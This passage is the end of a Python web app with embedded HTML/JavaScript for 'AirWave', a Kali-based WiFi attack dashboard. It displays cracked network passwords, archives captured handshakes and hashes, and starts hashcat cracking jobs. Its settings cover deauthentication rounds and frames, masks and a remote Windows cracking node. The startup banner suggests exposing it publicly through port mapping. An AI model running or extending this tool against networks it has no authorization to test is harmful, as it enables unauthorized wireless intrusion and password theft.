    + ' · 通过 <b style="color:#4ade80">' + passed + '</b> / 失败 <b style="color:#f87171">' + failed + '</b>'
    + (restored.ok ? '<br>结束后已恢复：CH ' + esc(restored.channel || '—') + ' / ' + esc(restored.width_mhz || 20) + ' MHz' : '')
    + '<br><span style="color:var(--text3)">指标是 monitor 射频宽度 + raw 注入基线；VHT20/40 与 HT 同宽，VHT80 单独验证 80 MHz。</span>';
  if (!results.length) {
    resEl.innerHTML = running ? '<div style="color:var(--text3);font-size:12px;">等待第一种模式...</div>' : '';
    return;
  }
  let html = '<table><thead><tr><th>模式</th><th>请求带宽</th><th>实际带宽</th><th>中心频率</th><th>发送 / 失败</th><th>pps</th><th>raw Mbps</th><th>判定</th></tr></thead><tbody>';
  results.forEach(r => {
    const center = r.center1_mhz ? (r.center1_mhz + ' MHz') : '—';
    const center2 = r.center2_mhz ? (' / ' + r.center2_mhz + ' MHz') : '';
    const verdict = r.status === 'ok'
      ? '<span class="badge badge-green">通过</span>'
      : '<span class="badge badge-red">' + esc(r.error || '未通过') + '</span>';
    html += '<tr>'
      + '<td style="font-family:var(--font-code);font-weight:600">' + esc(r.label || r.key) + '</td>'
      + '<td>' + esc(r.requested_width || '—') + ' MHz</td>'
      + '<td><b>' + esc(r.actual_width_mhz || '—') + '</b> MHz</td>'
      + '<td style="font-family:var(--font-code);font-size:11px">' + esc(center + center2) + '</td>'
      + '<td>' + esc(r.sent || 0) + ' / ' + esc(r.errors || 0) + '</td>'
      + '<td>' + esc(r.pps || 0) + '</td>'
      + '<td>' + esc(r.raw_mbps || 0) + '</td>'
      + '<td>' + verdict + '</td>'
      + '</tr>';
  });
  html += '</tbody></table>';
  resEl.innerHTML = html;
}

// ---- 已知 WiFi ----
async function loadKnown() {
  const r = await fetch('/api/known');
  const data = await r.json();
  const list = document.getElementById('known-list');
  if (!data.length) {
    list.innerHTML = '<div class="empty-state" style="grid-column:1/-1"><div class="icon">🔓</div><div>暂无已破解的 WiFi</div></div>';
    return;
  }
  list.innerHTML = data.map(k => `
    <div class="known-card">
      <button class="k-del" onclick="deleteKnown('${k.bssid}')">×</button>
      <div class="k-ssid">${escapeHtml(k.essid)}</div>
      <div class="k-bssid">${k.bssid} · CH ${k.channel}</div>
      <div class="k-password">${escapeHtml(k.password)}</div>
      <div class="k-meta">破解于 ${k.cracked_at}${k.client ? ' · 客户端 ' + k.client : ''}</div>
    </div>
  `).join('');
}

async function deleteKnown(bssid) {
  if (!confirm('确认删除这条记录？')) return;
  await fetch('/api/known/' + bssid, {method: 'DELETE'});
  loadKnown();
}

// ---- 资产管理 ----
async function loadAssets() {
  const r = await fetch('/api/assets');
  const files = await r.json();
  const list = document.getElementById('assets-list');
  if (!files.length) {
    list.innerHTML = '<div class="empty-state"><div class="icon">📁</div><div>暂无资产文件，攻击成功后自动归档</div></div>';
    return;
  }
  let html = '<table><thead><tr><th>文件名</th><th>类型</th><th>协议 / PMF</th><th>大小</th><th>归档时间</th><th>操作</th></tr></thead><tbody>';
  files.forEach(f => {
    const badge = f.type === '哈希文件'
      ? '<span class="badge badge-green">哈希</span>'
      : '<span class="badge badge-blue">抓包</span>';
    const sec = (f.protocol || f.pmf)
      ? (f.protocol ? '<span class="badge badge-blue" style="font-size:10px">' + escapeHtml(f.protocol) + '</span> ' : '')
        + (f.pmf ? pmfLabel(f.pmf) : '')
      : '<span style="color:var(--text3)">—</span>';
    html += '<tr>'
      + '<td style="font-family:var(--font-code);font-size:12px;">' + escapeHtml(f.name) + '</td>'
      + '<td>' + badge + '</td>'
      + '<td>' + sec + '</td>'
      + '<td>' + f.size_human + '</td>'
      + '<td style="color:var(--text2);font-size:12px;">' + f.modified + '</td>'
      + '<td style="white-space:nowrap;">'
      + (f.type === '哈希文件' ? '<button class="btn btn-sm btn-primary" onclick="crackAsset(\'' + f.name + '\')" style="margin-right:8px;">破解</button>' : '')
      + '<a href="/api/assets/' + encodeURIComponent(f.name) + '" download="' + f.name + '" class="btn btn-sm btn-ghost" style="text-decoration:none;margin-right:8px;">下载</a>'
      + '<button class="btn btn-sm btn-ghost" onclick="deleteAsset(\'' + f.name + '\')">删除</button>'
      + '</td></tr>';
  });
  html += '</tbody></table>';
  list.innerHTML = html;
}

async function deleteAsset(filename) {
  if (!confirm('确认删除 ' + filename + ' ?')) return;
  await fetch('/api/assets/' + encodeURIComponent(filename), {method: 'DELETE'});
  loadAssets();
}

async function crackAsset(filename) {
  if (!confirm('使用资产文件 ' + filename + ' 直接发起破解？')) return;
  await fetch('/api/attack/from_asset', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify(Object.assign({filename: filename}, collectAttackParams()))
  });
  // 跳转到攻击页面
  document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
  document.querySelectorAll('.panel').forEach(p => p.classList.remove('active'));
  document.querySelectorAll('.tab')[2].classList.add('active');
  document.getElementById('panel-attack').classList.add('active');
  document.getElementById('attack-target').innerHTML = '<span style="color:var(--text);font-weight:500;">从资产文件破解</span><span style="color:var(--text2);font-family:var(--font-code);font-size:12px;margin-left:12px;">' + filename + '</span>';
  document.getElementById('attack-btn').disabled = true;
  document.getElementById('attack-result').innerHTML = '';
  document.getElementById('attack-log').innerHTML = '';
  if (attackPoller) clearInterval(attackPoller);
  attackPoller = setInterval(pollAttack, 1500);
}

// ---- 配置 ----
function applyMaskPreset() {
  const sel = document.getElementById('cfg-mask-preset');
  if (sel.value) document.getElementById('cfg-mask').value = sel.value;
}

async function loadConfig() {
  const r = await fetch('/api/config');
  const c = await r.json();
  document.getElementById('cfg-host').value = c.windows_host || '';
  document.getElementById('cfg-port').value = c.windows_port || 22;
  document.getElementById('cfg-host-alt').value = c.windows_host_alt || '';
  document.getElementById('cfg-port-alt').value = c.windows_port_alt || 6666;
  document.getElementById('cfg-user').value = c.windows_user || '';
  document.getElementById('cfg-password').value = c.windows_password || '';
  document.getElementById('cfg-hashcat').value = c.hashcat_path || '';
  document.getElementById('cfg-scan').value = c.scan_duration || 20;
  document.getElementById('cfg-refresh').value = c.scan_refresh || 2;
  document.getElementById('cfg-continuous').checked = c.scan_continuous || false;
  document.getElementById('cfg-rounds').value = c.deauth_rounds || 3;
  document.getElementById('cfg-frames').value = c.deauth_frames || 10;
  document.getElementById('cfg-wait').value = c.deauth_wait || 18;
  document.getElementById('cfg-mode').value = c.hashcat_mode || '22000';
  document.getElementById('cfg-mask').value = c.hashcat_mask || '';
  document.getElementById('cfg-workload').value = c.hashcat_workload || 2;
  document.getElementById('cfg-device').value = (c.hashcat_device === 0 ? 0 : (c.hashcat_device || 2));
  document.getElementById('cfg-wordlist').value = c.wordlist_dir || '';
  document.getElementById('cfg-force').checked = c.hashcat_force !== false;
}

async function saveConfig() {
  const cfg = {
    windows_host: document.getElementById('cfg-host').value,
    windows_port: parseInt(document.getElementById('cfg-port').value) || 22,
    windows_host_alt: document.getElementById('cfg-host-alt').value,
    windows_port_alt: parseInt(document.getElementById('cfg-port-alt').value) || 6666,
    windows_user: document.getElementById('cfg-user').value,
    windows_password: document.getElementById('cfg-password').value,
    hashcat_path: document.getElementById('cfg-hashcat').value,
    scan_duration: parseInt(document.getElementById('cfg-scan').value) || 45,
    scan_refresh: parseInt(document.getElementById('cfg-refresh').value) || 2,
    scan_continuous: document.getElementById('cfg-continuous').checked,
    deauth_rounds: parseInt(document.getElementById('cfg-rounds').value) || 3,
    deauth_frames: parseInt(document.getElementById('cfg-frames').value) || 10,
    deauth_wait: parseInt(document.getElementById('cfg-wait').value) || 18,
    hashcat_mode: document.getElementById('cfg-mode').value,
    hashcat_mask: document.getElementById('cfg-mask').value,
    hashcat_workload: parseInt(document.getElementById('cfg-workload').value) || 2,
    hashcat_device: parseInt(document.getElementById('cfg-device').value) || 2,
    hashcat_force: document.getElementById('cfg-force').checked,
    wordlist_dir: document.getElementById('cfg-wordlist').value,
  };
  await fetch('/api/config', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify(cfg)
  });
  const s = document.getElementById('cfg-saved');
  s.style.display = 'inline';
  setTimeout(() => s.style.display = 'none', 2000);
}

async function testWorker() {
  const cfg = {
    windows_host: document.getElementById('cfg-host').value,
    windows_port: parseInt(document.getElementById('cfg-port').value) || 22,
    windows_host_alt: document.getElementById('cfg-host-alt').value,
    windows_port_alt: parseInt(document.getElementById('cfg-port-alt').value) || 6666,
    windows_user: document.getElementById('cfg-user').value,
    windows_password: document.getElementById('cfg-password').value,
    hashcat_path: document.getElementById('cfg-hashcat').value,
    scan_duration: parseInt(document.getElementById('cfg-scan').value) || 45,
    scan_refresh: parseInt(document.getElementById('cfg-refresh').value) || 2,
    deauth_rounds: parseInt(document.getElementById('cfg-rounds').value) || 3,
    deauth_frames: parseInt(document.getElementById('cfg-frames').value) || 10,
    deauth_wait: parseInt(document.getElementById('cfg-wait').value) || 18,
    hashcat_mode: document.getElementById('cfg-mode').value,
    hashcat_mask: document.getElementById('cfg-mask').value,
  };

  const btn = document.getElementById('test-btn');
  const resultDiv = document.getElementById('test-result');
  const statusDiv = document.getElementById('test-status');
  const stepsDiv = document.getElementById('test-steps');

  btn.disabled = true;
  btn.innerHTML = '<span class="spinner"></span> 测试中...';
  resultDiv.style.display = 'block';
  statusDiv.className = 'status-box status-running';
  statusDiv.innerHTML = '<span class="spinner"></span> 正在测试计算节点...';
  stepsDiv.innerHTML = '';

  try {
    const r = await fetch('/api/worker/test', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify(cfg)
    });
    const data = await r.json();

    if (data.ok) {
      statusDiv.className = 'status-box status-success';
      statusDiv.innerHTML = '✓ 计算节点测试全部通过，可以正常使用';
    } else {
      statusDiv.className = 'status-box status-failed';
      statusDiv.innerHTML = '✗ 测试未通过，请检查下方失败项';
    }

    if (data.results && data.results.length) {
      let html = '<table><thead><tr><th>检测项</th><th>状态</th><th>详情</th></tr></thead><tbody>';
      data.results.forEach(step => {
        const badge = step.ok
          ? '<span class="badge badge-green">通过</span>'
          : '<span class="badge badge-red">失败</span>';
        html += `<tr>
          <td style="font-weight:500">${escapeHtml(step.name)}</td>
          <td>${badge}</td>
          <td style="color:var(--text2);font-size:12px">${escapeHtml(step.detail || '')}</td>
        </tr>`;
      });
      html += '</tbody></table>';
      stepsDiv.innerHTML = html;
    }
  } catch (e) {
    statusDiv.className = 'status-box status-failed';
    statusDiv.textContent = '请求失败: ' + e.message;
  }

  btn.disabled = false;
  btn.textContent = '测试连接';
}

// 初始化
loadConfig();
refreshRegdomain();
// 启动时填充信道下拉：默认包含 DFS 52–144
renderLabChannelOptions();
</script>
</body>
</html>
"""

if __name__ == "__main__":
    import uvicorn
    print("=" * 55)
    print("  AirWave v0.7.2 已启动")
    print("  Kali 本地:  http://127.0.0.1:8000")
    print("  局域网访问: http://<Kali-IP>:8000")
    print("  公网访问:   路由器映射 8000 端口 -> Kali")
    print("=" * 55)
    try:
        _stats = backfill_vendor_labels()
        print(f"  厂商回填: AP {_stats['aps']} / 设备 {_stats['devices']}（变更 {_stats['changed']}）")
    except Exception as _e:
        print(f"  厂商回填跳过: {_e}")
    uvicorn.run(app, host="0.0.0.0", port=8000)











